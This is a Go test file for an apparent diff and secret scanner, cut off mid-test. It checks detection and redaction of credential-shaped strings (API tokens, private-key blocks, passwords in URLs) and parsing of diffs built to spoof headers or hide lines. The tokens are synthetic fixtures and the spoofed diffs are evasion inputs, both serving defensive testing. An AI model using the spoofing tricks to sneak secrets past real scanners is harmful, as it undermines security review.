package prescreens

import (
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"regexp"
	"runtime"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/mitchell-abbott/stewardkit/internal/checks"
	"github.com/mitchell-abbott/stewardkit/internal/testutil"
)

func buildAddedDiff(relPath, content string) string {
	trimmed := strings.TrimSuffix(content, "\n")
	lines := strings.Split(trimmed, "\n")
	var b strings.Builder
	b.WriteString("diff --git a/")
	b.WriteString(relPath)
	b.WriteString(" b/")
	b.WriteString(relPath)
	b.WriteString("\n--- /dev/null\n+++ b/")
	b.WriteString(relPath)
	b.WriteString("\n@@ -0,0 +1,")
	b.WriteString(itoa(len(lines)))
	b.WriteString(" @@\n")
	for _, ln := range lines {
		b.WriteByte('+')
		b.WriteString(ln)
		b.WriteByte('\n')
	}
	return b.String()
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	var buf [20]byte
	i := len(buf)
	for n > 0 {
		i--
		buf[i] = byte('0' + n%10)
		n /= 10
	}
	return string(buf[i:])
}

func writeTestFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", filepath.Dir(path), err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

type perfPosCase struct {
	name   string
	path   string
	line   string
	ruleID string
}

type perfNegCase struct {
	name string
	path string
	line string
}

type stripCommentCase struct {
	name    string
	path    string
	line    string
	wantCmt bool
	wantSub string
}

func assertPerfPosCases(t *testing.T, tmpDir string, cases []perfPosCase) {
	t.Helper()
	for _, tc := range cases {
		diff := buildAddedDiff(tc.path, tc.line+"\n")
		hits := ScanDiffPerformance(tmpDir, diff, "", []string{tc.path}, nil)
		found := false
		for _, h := range hits {
			if h.RuleID == tc.ruleID {
				found = true
				break
			}
		}
		if !found {
			t.Errorf("%s (%s): missed %s on %q; got %+v", tc.name, tc.path, tc.ruleID, tc.line, hits)
		}
	}
}

func assertPerfNegCases(t *testing.T, tmpDir string, cases []perfNegCase) {
	t.Helper()
	for _, tc := range cases {
		diff := buildAddedDiff(tc.path, tc.line+"\n")
		if hits := ScanDiffPerformance(tmpDir, diff, "", []string{tc.path}, nil); len(hits) != 0 {
			if tc.name != "" {
				t.Errorf("%s (%s): comment %q falsely triggered %+v", tc.name, tc.path, tc.line, hits)
			} else {
				t.Errorf("comment in %s %q falsely triggered %+v", tc.path, tc.line, hits)
			}
		}
	}
}

func assertStripCommentCases(t *testing.T, cases []stripCommentCase) {
	t.Helper()
	for _, tc := range cases {
		code, isCmt := StripLeadingCommentsForPath(tc.line, tc.path)
		if isCmt != tc.wantCmt {
			t.Errorf("%s (%s): isCommentOnly = %v, want %v (code=%q)", tc.name, tc.path, isCmt, tc.wantCmt, code)
			continue
		}
		if !tc.wantCmt && !strings.Contains(code, tc.wantSub) {
			t.Errorf("%s (%s): code = %q, want substring %q", tc.name, tc.path, code, tc.wantSub)
		}
	}
}

type commentSyntaxCase struct {
	path string
	want CommentSyntax
}

func assertCommentSyntaxCases(t *testing.T, cases []commentSyntaxCase) {
	t.Helper()
	for _, tc := range cases {
		if got := CommentSyntaxForPath(tc.path); got != tc.want {
			t.Errorf("CommentSyntaxForPath(%q) = %v, want %v", tc.path, got, tc.want)
		}
	}
}

func assertStripLeadingCommentsLinear(
	t *testing.T,
	label, input string,
	syntax CommentSyntax,
	wantCode string,
	wantIsCmt bool,
) {
	t.Helper()
	start := time.Now()
	code, isCmt := StripLeadingComments(input, syntax)
	if isCmt != wantIsCmt || code != wantCode {
		t.Fatalf("%s: got (len=%d, isCmt=%v), want (len=%d, isCmt=%v)", label, len(code), isCmt, len(wantCode), wantIsCmt)
	}
	if dt := time.Since(start); dt > testutil.LinearBudget(2*time.Second) {
		t.Fatalf("%s (%d bytes) took %v (> %v; non-linear blowup)", label, len(input), dt, testutil.LinearBudget(2*time.Second))
	}
}

func TestDiffParserHandlesCQuotedPathsBinaryAndSpoofing(t *testing.T) {
	diffText := strings.Join([]string{
		`diff --git a/sub/dir/file.py b/sub/dir/file.py`,
		`--- a/sub/dir/file.py`,
		`+++ b/sub/dir/file.py` + "\t2026-01-01 00:00:00",
		`@@ -1,2 +10,4 @@`,
		` context`,
		`-removed`,
		`+added_one`,
		`+++ /dev/null`,
		`+added_three` + "\r+++ /dev/null\x0cafter",
		`\ No newline at end of file`,
		`diff --git a/sub/bin.dat b/sub/bin.dat`,
		`Binary files /dev/null and b/sub/bin.dat differ`,
		`diff --git a/sub/deleted.py b/sub/deleted.py`,
		`--- a/sub/deleted.py`,
		`+++ /dev/null`,
		`@@ -1,1 +0,0 @@`,
		`-gone`,
		`diff --git "a/sub/caf\303\251\tname.py" "b/sub/caf\303\251\tname.py"`,
		`--- /dev/null`,
		`+++ "b/sub/caf\303\251\tname.py"`,
		`@@ -0,0 +1,1 @@`,
		`+x = 1`,
		`diff --git a/outside/other.py b/outside/other.py`,
		`--- /dev/null`,
		`+++ b/outside/other.py`,
		`@@ -0,0 +1,1 @@`,
		`+ignored = True`,
	}, "\n") + "\n"

	entries := IterDiffAddedLines(diffText, "sub")
	if len(entries) != 4 {
		t.Fatalf("expected 4 entries inside sub, got %d: %+v", len(entries), entries)
	}
	if entries[0].Path != "dir/file.py" || entries[0].Line != 11 || entries[0].Text != "added_one" {
		t.Fatalf("entry 0 mismatch: %+v", entries[0])
	}
	if entries[1].Path != "dir/file.py" || entries[1].Line != 12 || entries[1].Text != "++ /dev/null" {
		t.Fatalf("entry 1 spoofing mismatch: %+v", entries[1])
	}
	if entries[2].Path != "dir/file.py" || entries[2].Line != 13 || !strings.Contains(entries[2].Text, "after") {
		t.Fatalf("entry 2 embedded CR/FF mismatch: %+v", entries[2])
	}
	if entries[3].Path != "café\tname.py" || entries[3].GitPath != "sub/café\tname.py" || entries[3].Line != 1 || entries[3].Text != "x = 1" {
		t.Fatalf("entry 3 C-quoted octal/tab decode mismatch: %+v", entries[3])
	}

	t.Run("git_path_and_subpath_case_sensitivity", func(t *testing.T) {
		subDiff := strings.Join([]string{
			`diff --git a/Sub/Docs/guide.md b/Sub/Docs/guide.md`,
			`--- /dev/null`,
			`+++ b/Sub/Docs/guide.md`,
			`@@ -0,0 +1,2 @@`,
			`+# Guide`,
			`+second line`,
		}, "\n") + "\n"

		var sensitive []DiffAddedLine
		WalkDiffAddedLinesWithOptions(subDiff, "sub", false, func(entry DiffAddedLine) bool {
			sensitive = append(sensitive, entry)
			return true
		})
		if len(sensitive) != 0 {
			t.Fatalf("case-sensitive subpath expected 0 entries, got %+v", sensitive)
		}

		var insensitive []DiffAddedLine
		WalkDiffAddedLinesWithOptions(subDiff, "sub", true, func(entry DiffAddedLine) bool {
			insensitive = append(insensitive, entry)
			return true
		})
		if len(insensitive) != 2 {
			t.Fatalf("case-insensitive subpath expected 2 entries, got %+v", insensitive)
		}
		if insensitive[0].Path != "Docs/guide.md" || insensitive[0].GitPath != "Sub/Docs/guide.md" || insensitive[0].Line != 1 || insensitive[0].Text != "# Guide" {
			t.Fatalf("entry 0 mismatch: %+v", insensitive[0])
		}
		if insensitive[1].Path != "Docs/guide.md" || insensitive[1].GitPath != "Sub/Docs/guide.md" || insensitive[1].Line != 2 || insensitive[1].Text != "second line" {
			t.Fatalf("entry 1 mismatch: %+v", insensitive[1])
		}

		// Verify early stop when callback returns false.
		count := 0
		WalkDiffAddedLinesWithOptions(subDiff, "sub", true, func(DiffAddedLine) bool {
			count++
			return false
		})
		if count != 1 {
			t.Fatalf("expected early stop after 1 entry, got %d", count)
		}
	})

	t.Run("in_hunk_spoofed_plus_headers", func(t *testing.T) {
		spoofDiff := strings.Join([]string{
			`diff --git a/docs/real.md b/docs/real.md`,
			`--- a/docs/real.md`,
			`+++ b/docs/real.md`,
			`@@ -1,1 +1,5 @@`,
			` header`,
			`+++ /dev/null`,
			`+++ b/fake.md`,
			`+after_spoof_one`,
			`+after_spoof_two`,
		}, "\n") + "\n"

		var got []DiffAddedLine
		WalkDiffAddedLinesWithOptions(spoofDiff, "", false, func(entry DiffAddedLine) bool {
			got = append(got, entry)
			return true
		})
		if len(got) != 4 {
			t.Fatalf("expected 4 added lines without header hijack, got %d: %+v", len(got), got)
		}
		wantTexts := []string{"++ /dev/null", "++ b/fake.md", "after_spoof_one", "after_spoof_two"}
		for i, wantText := range wantTexts {
			if got[i].Path != "docs/real.md" || got[i].GitPath != "docs/real.md" || got[i].Line != i+2 || got[i].Text != wantText {
				t.Errorf("entry %d = %+v, want Path/GitPath=docs/real.md Line=%d Text=%q", i, got[i], i+2, wantText)
			}
		}
	})

	t.Run("git_c_quoted_filenames", func(t *testing.T) {
		quotedDiff := strings.Join([]string{
			`diff --git "a/dir/has \"quote\".md" "b/dir/has \"quote\".md"`,
			`--- /dev/null`,
			`+++ "b/dir/has \"quote\".md"`,
			`@@ -0,0 +1,1 @@`,
			`+quoted content`,
			`diff --git "a/Sub/dir/has \"quote\".md" "b/Sub/dir/has \"quote\".md"`,
			`--- /dev/null`,
			`+++ "b/Sub/dir/has \"quote\".md"`,
			`@@ -0,0 +1,1 @@`,
			`+sub quoted content`,
		}, "\n") + "\n"

		var rootEntries []DiffAddedLine
		WalkDiffAddedLinesWithOptions(quotedDiff, "", false, func(entry DiffAddedLine) bool {
			rootEntries = append(rootEntries, entry)
			return true
		})
		if len(rootEntries) != 2 {
			t.Fatalf("expected 2 root C-quoted entries, got %+v", rootEntries)
		}
		if rootEntries[0].Path != `dir/has "quote".md` || rootEntries[0].GitPath != `dir/has "quote".md` || rootEntries[0].Text != "quoted content" {
			t.Fatalf("root C-quoted entry 0 mismatch: %+v", rootEntries[0])
		}

		var subEntries []DiffAddedLine
		WalkDiffAddedLinesWithOptions(quotedDiff, "sub", true, func(entry DiffAddedLine) bool {
			subEntries = append(subEntries, entry)
			return true
		})
		if len(subEntries) != 1 {
			t.Fatalf("expected 1 subpath C-quoted entry, got %+v", subEntries)
		}
		if subEntries[0].Path != `dir/has "quote".md` || subEntries[0].GitPath != `Sub/dir/has "quote".md` || subEntries[0].Text != "sub quoted content" {
			t.Fatalf("subpath C-quoted entry mismatch: %+v", subEntries[0])
		}
	})

	t.Run("binary_patch_skipping", func(t *testing.T) {
		binDiff := strings.Join([]string{
			`diff --git a/assets/logo.png b/assets/logo.png`,
			`Binary files /dev/null and b/assets/logo.png differ`,
			`+++ b/should_not_parse.md`,
			`@@ -0,0 +1,1 @@`,
			`+leaked_from_binary_files`,
			`diff --git a/assets/data.bin b/assets/data.bin`,
			`index 0000000..1111111 100644`,
			`GIT binary patch`,
			`literal 4`,
			`+++ b/should_not_parse_either.md`,
			`@@ -0,0 +1,1 @@`,
			`+leaked_from_git_binary_patch`,
			`diff --git a/docs/ok.md b/docs/ok.md`,
			`--- /dev/null`,
			`+++ b/docs/ok.md`,
			`@@ -0,0 +1,1 @@`,
			`+clean_after_binary`,
		}, "\n") + "\n"

		var got []DiffAddedLine
		WalkDiffAddedLinesWithOptions(binDiff, "", false, func(entry DiffAddedLine) bool {
			got = append(got, entry)
			return true
		})
		if len(got) != 1 {
			t.Fatalf("expected only 1 entry after skipping binary patches, got %d: %+v", len(got), got)
		}
		if got[0].Path != "docs/ok.md" || got[0].GitPath != "docs/ok.md" || got[0].Line != 1 || got[0].Text != "clean_after_binary" {
			t.Fatalf("post-binary entry mismatch: %+v", got[0])
		}
	})
}

func TestSecretScanDetectsTokensRedactsSnippetsAndSkipsPlaceholders(t *testing.T) {
	// Construct synthetic tokens dynamically so no literal secret lives in test source.
	ghClassic := "ghp_" + strings.Repeat("aB3d", 9)
	ghPat := "github_pat_" + strings.Repeat("9zXyW8vU7tS6", 2)
	pypiTok := "pypi-" + strings.Repeat("kLmN2pQr", 5)
	awsReal := "AKIA" + "7X9Q2M4P8L3K5N6W"
	awsDocPlaceholder := "AKIA" + "IOSFODNN7EXAMPLE"
	slackTok := "xoxb-" + "1234567890-abcdef123456"
	stripeTok := "sk_live_" + strings.Repeat("51AbCdEf98", 3)
	aiAntTok := "sk-ant-api03-" + strings.Repeat("qR7sT9uV1wX3", 2)
	aiProjTok := "sk-proj-" + strings.Repeat("mN4pQ6rS8tU2", 2)
	realURLPw := "MyS3cr3tP4ssword99"
	realURL := "https://" + "svc_admin:" + realURLPw + "@db.prod.internal:5432/app"
	pemHeader := "-----BEGIN RSA " + "PRIVATE KEY-----"
	pemBody := "MIIEpAIBAAKCAQEA7fakeKeyMaterialLine1234567890"
	pemFooter := "-----END RSA " + "PRIVATE KEY-----"

	diffLines := []string{
		"diff --git a/src/secrets.py b/src/secrets.py",
		"--- a/src/secrets.py",
		"+++ b/src/secrets.py",
		"@@ -1,2 +1,22 @@",
		" # context line",
		"-old_removed = 1",
		"+PEM = '" + pemHeader + "'  # allow-secret",
		"+KEY_BODY = '" + pemBody + "'",
		"+PEM_END = '" + pemFooter + "'",
		"+GH1 = '" + ghClassic + "'  # pragma: allowlist secret",
		"+GH2 = '" + ghPat + "'",
		"+PYPI = '" + pypiTok + "'",
		"+AWS_REAL = '" + awsReal + "'",
		"+AWS_DOC = '" + awsDocPlaceholder + "'",
		"+AWS_SAME = 'AKIA" + strings.Repeat("A", 16) + "'",
		"+GH_PLACEHOLDER = 'ghp_REDACTED" + strings.Repeat("xY9z", 8) + "'",
		"+SLACK = '" + slackTok + "'",
		"+STRIPE = '" + stripeTok + "'",
		"+ANT = '" + aiAntTok + "'",
		"+PROJ = '" + aiProjTok + "'",
		"+DB_URL = '" + realURL + "'",
		"+TMPL_URL_1 = 'https://user:${SUPER_SECRET_PW}@db.prod.internal/app'",
		"+TMPL_URL_2 = 'https://user:{{SUPER_SECRET_PW}}@db.prod.internal/app'",
		"+TMPL_URL_3 = 'https://user:{password_var}@db.prod.internal/app'",
		"+DOC_URL_1 = 'https://admin:RealLookingPass99@example.com/api'",
		"+DOC_URL_2 = 'https://admin:RealLookingPass99@localhost/api'",
		"+DOC_URL_3 = 'https://user:password@db.prod.internal/api'",
		"+++ /dev/null",
		"+SPOOF = 'before'\r+++ /dev/null\x0c" + ghClassic,
		`\ No newline at end of file`,
	}
	diffText := strings.Join(diffLines, "\n") + "\n"

	addedEntries := IterDiffAddedLines(diffText, "")
	if len(addedEntries) == 0 || addedEntries[0].Path != "src/secrets.py" || addedEntries[0].Line != 2 {
		t.Fatalf("unexpected first added entry: %+v", addedEntries[0])
	}
	last := addedEntries[len(addedEntries)-1]
	if last.Path != "src/secrets.py" || !strings.Contains(last.Text, ghClassic) {
		t.Fatalf("spoofed last added entry missed secret: %+v", last)
	}

	findings := ScanDiffSecrets(diffText, "", nil)
	counts := map[string]int{}
	for _, f := range findings {
		counts[f.RuleID]++
	}
	if counts["private_key_header"] != 1 {
		t.Fatalf("expected 1 private_key_header, got %d", counts["private_key_header"])
	}
	if counts["github_token"] != 3 {
		t.Fatalf("expected 3 github_token, got %d", counts["github_token"])
	}
	if counts["pypi_token"] != 1 {
		t.Fatalf("expected 1 pypi_token, got %d", counts["pypi_token"])
	}
	if counts["aws_access_key"] != 1 {
		t.Fatalf("expected 1 aws_access_key, got %d", counts["aws_access_key"])
	}
	if counts["slack_token"] != 1 {
		t.Fatalf("expected 1 slack_token, got %d", counts["slack_token"])
	}
	if counts["stripe_live_key"] != 1 {
		t.Fatalf("expected 1 stripe_live_key, got %d", counts["stripe_live_key"])
	}
	if counts["ai_provider_key"] != 2 {
		t.Fatalf("expected 2 ai_provider_key, got %d", counts["ai_provider_key"])
	}
	if counts["url_embedded_credentials"] != 1 {
		t.Fatalf("expected 1 url_embedded_credentials, got %d", counts["url_embedded_credentials"])
	}

	rawSecrets := []string{
		ghClassic, ghPat, pypiTok, awsReal, slackTok, stripeTok,
		aiAntTok, aiProjTok, realURLPw, pemBody,
	}
	for _, f := range findings {
		if f.Category != CategorySecret || f.Severity != SeverityFail {
			t.Fatalf("unexpected finding metadata: %+v", f)
		}
		for _, raw := range rawSecrets {
			if strings.Contains(f.Snippet, raw) || strings.Contains(f.Summary, raw) {
				t.Fatalf("raw secret %q leaked in finding %+v", raw, f)
			}
		}
	}

	// Direct redaction keeps placeholders intact while redacting real tokens.
	redactedSample := RedactSecretsInText("doc=" + awsDocPlaceholder + " real=" + awsReal)
	if !strings.Contains(redactedSample, awsDocPlaceholder) || strings.Contains(redactedSample, awsReal) || !strings.Contains(redactedSample, "AKIA***REDACTED***") {
		t.Fatalf("unexpected direct redaction output: %q", redactedSample)
	}

	// R1-2: Single-line inline escaped-\n PEM redaction must NOT corrupt subsequent normal lines.
	inlinePemSecret := "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC9"
	inlinePemText := "+KEY = \"" + pemHeader + `\n` + inlinePemSecret + `\n` + pemFooter + "\"\n+NORMAL_LINE_AFTER = 'keep_me_intact'\n"
	redactedInline := RedactSecretsInText(inlinePemText)
	if strings.Contains(redactedInline, inlinePemSecret) ||
		!strings.Contains(redactedInline, "***REDACTED PEM KEY MATERIAL***") ||
		!strings.Contains(redactedInline, "+NORMAL_LINE_AFTER = 'keep_me_intact'") {
		t.Fatalf("inline PEM redaction mismatch: %q", redactedInline)
	}

	// R1-2: In-hunk `+++ ` / `--- ` lines inside a multiline PEM block must NOT terminate redaction early.
	headerTrailSecret := "TRAILING_SECRET_ON_HEADER_LINE_XYZ"
	postSpoofPemSecret := "MIIEpAIBAAKCAQEAPostSpoofSecretLine987654"
	footerLeadSecret := "LEADING_SECRET_BEFORE_FOOTER_ABC"
	spoofPemText := strings.Join([]string{
		"+" + pemHeader + headerTrailSecret,
		"+MIIE_FIRST_LINE_SECRET",
		"+++ b/fake_header.py",
		"--- a/fake_header.py",
		"+" + postSpoofPemSecret,
		"+" + footerLeadSecret + pemFooter,
		"+SAFE_AFTER_FOOTER = 42",
	}, "\n") + "\n"
	redactedSpoofPem := RedactSecretsInText(spoofPemText)
	for _, leaked := range []string{headerTrailSecret, "MIIE_FIRST_LINE_SECRET", postSpoofPemSecret, footerLeadSecret} {
		if strings.Contains(redactedSpoofPem, leaked) {
			t.Fatalf("PEM secret %q leaked in %q", leaked, redactedSpoofPem)
		}
	}
	if !strings.Contains(redactedSpoofPem, "+SAFE_AFTER_FOOTER = 42") {
		t.Fatalf("safe line after PEM footer corrupted: %q", redactedSpoofPem)
	}

	// R1-2: PGP PRIVATE KEY BLOCK headers and bodies are detected and redacted.
	pgpHeader := "-----BEGIN PGP " + "PRIVATE KEY BLOCK-----"
	pgpBody := "lQOYBGPgpSecretMaterialLine1234567890"
	pgpFooter := "-----END PGP " + "PRIVATE KEY BLOCK-----"
	pgpDiff := buildAddedDiff("src/pgp.py", pgpHeader+"\n"+pgpBody+"\n"+pgpFooter+"\n")
	pgpHits := ScanDiffSecrets(pgpDiff, "", nil)
	if len(pgpHits) == 0 || pgpHits[0].RuleID != "private_key_header" {
		t.Fatalf("expected PGP private_key_header hit, got %+v", pgpHits)
	}
	pgpRedacted := RedactSecretsInText(pgpDiff)
	if strings.Contains(pgpRedacted, pgpBody) || !strings.Contains(pgpRedacted, "***REDACTED PEM KEY MATERIAL***") {
		t.Fatalf("PGP body not redacted: %q", pgpRedacted)
	}

	// R1-5: Hardened edge cases.
	pypiDashEnd := "pypi-" + strings.Repeat("AbCd1234", 4) + "-"
	projDashEnd := "sk-proj-" + strings.Repeat("mN4pQ6rS8tU2", 2) + "-"
	awsUnderscoreAdj := "AWS_" + awsReal
	pypiSmuggled := "pypi-" + strings.Repeat("kLmN2pQr", 4) + "-example"
	patSmuggled := "github_pat_" + strings.Repeat("9zXyW8vU7tS6", 2) + "_DUMMY"
	urlTmplSmuggledPw := "RealP4ss${1}"
	urlTmplSmuggled := "https://svc:" + urlTmplSmuggledPw + "@prod.internal/api"
	pgPw := "PgPr0dS3cr3tPass99"
	pgURL := "postgres://svc:" + pgPw + "@db.prod.internal:5432/app"
	longPw := strings.Repeat("L0ngPr0dP4ss", 13) // 156 chars (>128, <=512)
	longURL := "https://svc:" + longPw + "@vault.prod.internal/api"

	hardenedBody := strings.Join([]string{
		"A = '" + pypiDashEnd + "'",
		"B = '" + projDashEnd + "'",
		"C = '" + awsUnderscoreAdj + "'",
		"D = '" + pypiSmuggled + "'",
		"E = '" + patSmuggled + "'",
		"F = '" + urlTmplSmuggled + "'",
		"G = '" + pgURL + "'",
		"H = '" + longURL + "'",
		"I = 'ghp_EXAMPLE_REDACTED_PLACEHOLDER_1234'",
	}, "\n") + "\n"
	hardenedDiff := buildAddedDiff("src/hardened.py", hardenedBody)
	hardenedHits := ScanDiffSecrets(hardenedDiff, "", nil)
	hCounts := map[string]int{}
	for _, h := range hardenedHits {
		hCounts[h.RuleID]++
	}
	if hCounts["pypi_token"] != 2 || hCounts["ai_provider_key"] != 1 ||
		hCounts["aws_access_key"] != 1 || hCounts["github_token"] != 1 ||
		hCounts["url_embedded_credentials"] != 3 {
		t.Fatalf("unexpected hardened counts: %+v", hCounts)
	}
	hardenedRedacted := RedactSecretsInText(hardenedDiff)
	for _, secretVal := range []string{
		pypiDashEnd, projDashEnd, awsReal, pypiSmuggled,
		patSmuggled, urlTmplSmuggledPw, pgPw, longPw,
	} {
		if strings.Contains(hardenedRedacted, secretVal) {
			t.Fatalf("secret %q leaked in hardenedRedacted", secretVal)
		}
		for _, h := range hardenedHits {
			if strings.Contains(h.Snippet, secretVal) {
				t.Fatalf("secret %q leaked in snippet %q", secretVal, h.Snippet)
			}
		}
	}
	if !strings.Contains(hardenedRedacted, "ghp_EXAMPLE_REDACTED_PLACEHOLDER_1234") {
		t.Fatalf("placeholder token was unexpectedly redacted")
	}

	// R2-MEDIUM-1 & R2-LOW-1 cases.
	tmplUserPw := "R2Pr0dS3cr3tPass88"
	tmplUserURL := "postgres://%DB_USER%:" + tmplUserPw + "@db.prod.company.com:5432/app"
	pctPunctPw := "%MyPr0dP4ss!99%"
	pctPunctURL := "postgres://svc:" + pctPunctPw + "@db.prod.company.com/app"
	bracePunctPw := "{MyPr0dP4ss!99}"
	bracePunctURL := "https://svc:" + bracePunctPw + "@api.prod.company.com/v1"
	ghPatDashSfx := "github_pat_" + strings.Repeat("7aBcDeFgHiJk", 2) + "-prod"
	slackUnderSfx := "xoxb-" + "9876543210-zyxwvut98765" + "_backup"

	r2Body := strings.Join([]string{
		"U1 = '" + tmplUserURL + "'",
		"U2 = '" + pctPunctURL + "'",
		"U3 = '" + bracePunctURL + "'",
		"U_SAFE1 = 'postgres://svc:${DB_PASSWORD}@db.prod.company.com/app'",
		"U_SAFE2 = 'postgres://svc:%DB_PASS%@db.prod.company.com/app'",
		"T1 = '" + ghPatDashSfx + "'",
		"T2 = '" + slackUnderSfx + "'",
	}, "\n") + "\n"
	r2Diff := buildAddedDiff("src/r2_secrets.py", r2Body)
	r2Hits := ScanDiffSecrets(r2Diff, "", nil)
	r2Counts := map[string]int{}
	for _, h := range r2Hits {
		r2Counts[h.RuleID]++
	}
	if r2Counts["url_embedded_credentials"] != 3 || r2Counts["github_token"] != 1 || r2Counts["slack_token"] != 1 {
		t.Fatalf("unexpected R2 counts: %+v", r2Counts)
	}
	r2Redacted := RedactSecretsInText(r2Diff)
	for _, leaked := range []string{
		tmplUserPw, pctPunctPw, bracePunctPw,
		strings.Repeat("7aBcDeFgHiJk", 2), "9876543210-zyxwvut98765",
	} {
		if strings.Contains(r2Redacted, leaked) {
			t.Fatalf("R2 secret %q leaked in redacted diff", leaked)
		}
	}
	if !strings.Contains(r2Redacted, "postgres://svc:${DB_PASSWORD}@db.prod.company.com/app") ||
		!strings.Contains(r2Redacted, "postgres://svc:%DB_PASS%@db.prod.company.com/app") {
		t.Fatalf("safe template URLs were over-redacted: %q", r2Redacted)
	}

	// Policy file `.stewardkit.toml` can NEVER be exempted from secret scanning.
	policyDiff := buildAddedDiff(".stewardkit.toml", "[stewardkit]\n# token = "+pypiTok+"\n")
	policyHits := ScanDiffSecrets(policyDiff, "", []string{".stewardkit.toml"})
	if len(policyHits) != 1 || policyHits[0].RuleID != "pypi_token" || strings.Contains(policyHits[0].Snippet, pypiTok) {
		t.Fatalf("policy file exemption bypass: %+v", policyHits)
	}

	// Regular exempt path IS skipped.
	exemptDiff := buildAddedDiff("docs/findings.md", "Exempt ref: "+ghClassic+"\n")
	exemptHits := ScanDiffSecrets(exemptDiff, "", []string{"docs/findings.md"})
	if len(exemptHits) != 0 {
		t.Fatalf("expected exempt file to be skipped, got %+v", exemptHits)
	}

	t.Run("PRE120_SEC_1_RedactLineExcerpt_and_AdvancePEMState", func(t *testing.T) {
		pat := "ghp_" + strings.Repeat("A1b2C3d4E5", 4)
		pemHdr := "-----BEGIN " + "RSA PRIVATE KEY-----"
		pemFtr := "-----END " + "RSA PRIVATE KEY-----"
		urlPw := "Sup3rS3cretPw!"
		credURL := "https://deploy:" + urlPw + "@internal.corp/api"

		// Non-secret trimming & exact maxRunes preservation (no unexpected suffix).
		plain, inPEM := RedactLineExcerpt("   hello world 12345   ", 11, false)
		if plain != "hello world" || inPEM {
			t.Fatalf("plain RedactLineExcerpt = (%q, %v), want (%q, false)", plain, inPEM, "hello world")
		}
		if empty, next := RedactLineExcerpt("abc", 0, false); empty != "" || next {
			t.Fatalf("maxRunes=0 got (%q, %v), want (\"\", false)", empty, next)
		}

		// Token straddling rune 120 must be redacted BEFORE truncation.
		straddle120 := strings.Repeat("x", 112) + " " + pat + " expects 42"
		ex120, next := RedactLineExcerpt(straddle120, 120, false)
		if next || strings.Contains(ex120, pat[4:10]) || strings.Contains(ex120, pat) {
			t.Fatalf("rune-120 straddling token leaked: %q (next=%v)", ex120, next)
		}
		if len([]rune(ex120)) > 120 {
			t.Fatalf("excerpt exceeded 120 runes: %d", len([]rune(ex120)))
		}

		// Token straddling byte 8192 after a giant single-line PEM block shrinks into the first 120 runes.
		giantPEMAndPAT := pemHdr + " " + strings.Repeat("B", 8120) + " " + pemFtr + " " + pat + " " + strings.Repeat("z", 1200)
		ex8192, next := RedactLineExcerpt(giantPEMAndPAT, 120, false)
		if next || strings.Contains(ex8192, pat[4:10]) || strings.Contains(ex8192, pat) || strings.Contains(ex8192, "BBBBBBBB") {
			t.Fatalf("byte-8192 straddling secret leaked: %q (next=%v)", ex8192, next)
		}
		if !strings.Contains(ex8192, "***REDACTED PEM KEY MATERIAL***") {
			t.Fatalf("expected PEM redaction marker in %q", ex8192)
		}

		// Multiline PEM tracking across header -> body -> footer with trailing credentialed URL.
		s1 := AdvancePEMState(pemHdr, false)
		if !s1 {
			t.Fatalf("AdvancePEMState(header) = false, want true")
		}
		exBody, s2 := RedactLineExcerpt("MIIEpAIBAAKCAQEA+12ms/secretBase64Payload", 120, s1)
		if !s2 || exBody != "***REDACTED PEM KEY MATERIAL***" {
			t.Fatalf("PEM body RedactLineExcerpt = (%q, %v), want (***REDACTED PEM KEY MATERIAL***, true)", exBody, s2)
		}
		exFooter, s3 := RedactLineExcerpt("tailBase64Secret "+pemFtr+" "+credURL, 120, s2)
		if s3 || strings.Contains(exFooter, "tailBase64Secret") || strings.Contains(exFooter, urlPw) {
			t.Fatalf("PEM footer RedactLineExcerpt leaked secret: (%q, %v)", exFooter, s3)
		}
		if !strings.Contains(exFooter, "***REDACTED PEM KEY MATERIAL***") || !strings.Contains(exFooter, "https://***REDACTED***@internal.corp") {
			t.Fatalf("expected both PEM and URL redaction markers in %q", exFooter)
		}

		// PRE120-R1-1: RedactDocumentLine (diff-prefix-free) and TruncateExcerptRunes.
		docBenign, docPEM := RedactDocumentLine("Plain prose with 42 items.", false)
		if docBenign != "Plain prose with 42 items." || docPEM {
			t.Fatalf("benign RedactDocumentLine = (%q, %v)", docBenign, docPEM)
		}

		// Figure-shaped URL password and hyphenated Slack/PyPI/AI tokens (split literals so repo secret_scan passes).
		figURL := "https://deploy:" + "$987654321.99" + "@internal.corp/api"
		slackTok := "xoxb-" + "123456-9876543210ms-abcdef1234"
		pypiFigTok := "pypi-" + "AgEIcHlwaS5vcmc-2026-05-01-abcdef0123456789"
		aiFigTok := "sk-proj-" + "abcdef0123456-88888ms-7890abcd"
		docSecretsLine := figURL + " " + slackTok + " " + pypiFigTok + " " + aiFigTok
		docRed, docPEM := RedactDocumentLine(docSecretsLine, false)
		if docPEM {
			t.Fatalf("secret token line unexpectedly set inPEMBody=true: %q", docRed)
		}
		for _, leaked := range []string{"$987654321.99", "987654321.99", "9876543210ms", "2026-05-01", "88888ms"} {
			if strings.Contains(docRed, leaked) {
				t.Errorf("RedactDocumentLine leaked figure-shaped secret %q in %q", leaked, docRed)
			}
		}

		// Single-line PEM with figure-shaped body + trailing prose and token.
		singleLineDoc := "- Single-line PEM expects 7 " + pemHdr + " MIIE+55555ms/key " + pemFtr + " " + figURL
		singleRed, docPEM := RedactDocumentLine(singleLineDoc, false)
		if docPEM {
			t.Fatalf("closed single-line PEM left inPEMBody=true: %q", singleRed)
		}
		for _, leaked := range []string{"55555ms", "MIIE", "$987654321.99"} {
			if strings.Contains(singleRed, leaked) {
				t.Errorf("single-line PEM RedactDocumentLine leaked %q in %q", leaked, singleRed)
			}
		}
		if !strings.Contains(singleRed, "expects 7") || !strings.Contains(singleRed, "***REDACTED PEM KEY MATERIAL***") || !strings.Contains(singleRed, "https://***REDACTED***@internal.corp/api") {
			t.Errorf("unexpected single-line PEM RedactDocumentLine output: %q", singleRed)
		}

		// Multiline PEM body starting with '+' MUST NOT leak leading '+'.
		for _, bodyLine := range []string{"+9876543210ms/base64Payload", "+PRIVATE KEY decoy", "-MIIEbase64", " MIIEbase64"} {
			redBody, nextPEM := RedactDocumentLine(bodyLine, true)
			if !nextPEM || redBody != "***REDACTED PEM KEY MATERIAL***" {
